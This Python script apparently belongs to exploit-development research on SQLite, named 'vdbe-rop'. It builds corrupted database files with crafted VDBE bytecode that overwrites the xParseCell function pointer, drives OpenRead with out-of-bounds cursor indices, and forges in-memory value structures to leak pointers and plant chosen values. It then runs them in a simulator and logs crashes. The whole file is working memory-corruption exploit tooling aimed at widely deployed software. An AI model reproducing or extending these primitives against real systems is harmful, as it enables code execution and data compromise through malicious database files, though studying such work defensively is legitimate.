#!/usr/bin/env python3
"""experiments2.py - vdbe-rop follow-ups: full 8-byte xParseCell overwrite, OpenRead OOB indices
(positive and negative), forged-Mem variants. Logs to ./exp_logs2/."""
import os, subprocess, sys, importlib.util
HERE = os.path.dirname(os.path.abspath(__file__))
WORK = os.environ.get('WORK', '/tmp/vdbe-rop')
SIM = os.path.join(WORK, 'sim_rop')
SQLITE = os.environ.get('SQLITE', '/tmp/heap-prim/sqlite3_354')
RUN = os.path.join(WORK, 'exp2')
OUT = os.path.join(HERE, 'exp_logs2')
os.makedirs(RUN, exist_ok=True); os.makedirs(OUT, exist_ok=True)
sys.path.insert(0, HERE)
import gen_rop2 as G2
_spec = importlib.util.spec_from_file_location('gen_rop', os.path.join(HERE, '..', 'vdbe-target', 'gen_vdbe.py'))
G = importlib.util.module_from_spec(_spec); _spec.loader.exec_module(G)

def s32(x):
    x &= 0xffffffff
    return x - 0x100000000 if x >= 0x80000000 else x

def op_(opcode, p4type=0, p5=0, p1=0, p2=0, p3=0, p4=0, nExec=0, nCycle=0):
    b = bytearray(G.op(opcode, p4type, p5, p1, p2, p3, p4))
    b[24:32] = (nExec & ((1 << 64) - 1)).to_bytes(8, 'little')
    b[32:40] = (nCycle & ((1 << 64) - 1)).to_bytes(8, 'little')
    return bytes(b)

def build_db(db, ops, nrows=3):
    for f in (db,):
        try: os.remove(f)
        except FileNotFoundError: pass
    payload = G2.payload_from_ops(*ops)
    T = G.make_db(db, G.R_DEF, G.K_DEF, SQLITE)
    G.corrupt_and_patch(db, T, payload)
    G.add_n_and_trap(db, SQLITE, nrows)

def run(name, ops, env=None, nrows=3):
    db = os.path.join(RUN, name + '.db'); out = os.path.join(RUN, name + '_out.db')
    for f in (db, out):
        try: os.remove(f)
        except FileNotFoundError: pass
    build_db(db, ops, nrows)
    e = dict(os.environ)
    if env: e.update(env)
    p = subprocess.run([SIM, 'run', db, out], capture_output=True, env=e, timeout=30)
    log = (p.stdout + p.stderr).decode('utf-8', 'replace')
    open(os.path.join(OUT, name + '.log'), 'w').write(log)
    vac = [l for l in log.splitlines() if l.startswith('VACUUM')]
    segv = [l for l in log.splitlines() if l.startswith('NBSEGV')]
    return p.returncode, (vac[0] if vac else ''), (segv[0] if segv else ''), log

def show(tag, rc, vac, segv):
    print('%-26s rc=%-4d %s %s' % (tag, rc, vac[:80], segv[:90]))

# 1. full 8-byte xParseCell overwrite: low32=0x56789abc, high32=0x00001234 -> 0x0000123456789abc
def be32(x): return int.from_bytes(x.to_bytes(4, 'big'), 'little')
ops = (G.op(101, p1=2, p2=1081, p3=s32(be32(0x56789abc))),
       G.op(101, p1=2, p2=1082, p3=s32(be32(0x00001234))),
       G.op(G.OP_HALT, p1=0, p2=0))
rc, vac, segv, log = run('xparsecell_full', ops)
show('xparsecell_full', rc, vac, segv)

# 2. OpenRead positive P1 variants; Halt second opcode (keeps op1 Noop? use op1=Halt)
for p1 in (6, 8, 10, 12, 14, 16):
    ops = (G.op(113, p1=p1, p2=3, p3=0), G.op(G.OP_HALT, p1=0, p2=0), b'')
    rc, vac, segv, log = run('or_p%d_halt' % p1, ops, env={'NB_OPTRACE': '1'})
    show('or_p%d_halt' % p1, rc, vac, segv)
    lines = [l for l in log.splitlines() if l.strip().startswith('NVAR ')]
    if lines: print('    ' + lines[-2][:110]); print('    ' + lines[-1][:110])

# 3. OpenRead negative P1: apCsr[P1] = aOp + 864 + 8*P1
# P1=-102 -> aOp+48 (forged Mem.u), P1=-101 -> aOp+56 (forged Mem.z)
for p1 in (-101, -102, -100, -99):
    ops = (G.op(113, p1=p1, p2=3, p3=0), G.op(G.OP_HALT, p1=0, p2=0), b'')
    rc, vac, segv, log = run('or_pm%d_halt' % (-p1), ops, env={'NB_OPTRACE': '1'})
    show('or_pm%d_halt' % (-p1), rc, vac, segv)

# 4. op0=OpenRead(-101) [writes VdbeCursor* to aOp+56 = forged Mem.z, op1.p4 only]
#    op1=Variable(-14 -> r4) with forged Mem flags=MEM_Str(2), n=8: read 8 bytes at ptr as text
#    op2=ResultRow(4,1)
# forged Mem at aOp+48 (op1 bytes 8..39 + op2 bytes 0..7):
#   u    = op1 p2,p3        = 0
#   z    = op1 p4 (56..63)  -> overwritten by OpenRead
#   n    = op1 nExec[0:4]   = 8
#   flags= op1 nExec[4:8]   = 0x2  (MEM_Str)
#   szMalloc/uTemp/db/... = nCycle low/high + op2 bytes 0..7
m = 0x0000000200000008  # little endian bytes: n=8 (low 4), flags=2 (high 4)
op0 = G.op(113, p1=-101, p2=3, p3=0)
op1 = op_(79, p1=-14, p2=4, nExec=m)
op2 = op_(85, p1=4, p2=1)[:22]
rc, vac, segv, log = run('forge_str_ptr', (op0, op1, op2), env={'NB_OPTRACE': '1'})
show('forge_str_ptr', rc, vac, segv)
for l in log.splitlines():
    if l.strip().startswith('NVAR ') or l.strip().startswith('NMEM 4 '):
        print('    ' + l[:120])

# 5. forged Mem regardless of OpenRead: flags=MEM_Int(4), u=0x1122334455667788, z=0, n=0
#    OP_Variable(-14 -> r4) -> ResultRow -> FTS5 reads val=0x1122334455667788
#    (op1 bytes: p2=low32(u), p3=high32(u); n=0, flags=4)
op0 = G.op(G.OP_NOOP, p1=1, p2=3)
op1 = op_(79, p1=-14, p2=4, p3=0x11223344, nExec=0x0000000400000000)  # p2=0 -> u=0? set p2 separately
# build op1 manually: opcode 79, p4type 0, p5 0, p1=-14, p2=low32(u), p3=high32(u), p4=0
b = bytearray(G.op(79, p1=-14, p2=s32(0x55667788), p3=s32(0x11223344)))
b[24:32] = (0x0000000400000000).to_bytes(8, 'little')
op1 = bytes(b)
op2 = op_(85, p1=4, p2=1)[:22]
rc, vac, segv, log = run('forge_int', (op0, op1, op2), env={'NB_OPTRACE': '1'})
show('forge_int', rc, vac, segv)
for l in log.splitlines():
    if l.strip().startswith('NMEM 4 ') or l.startswith('VACUUM'):
        print('    ' + l[:120])
print('DONE')
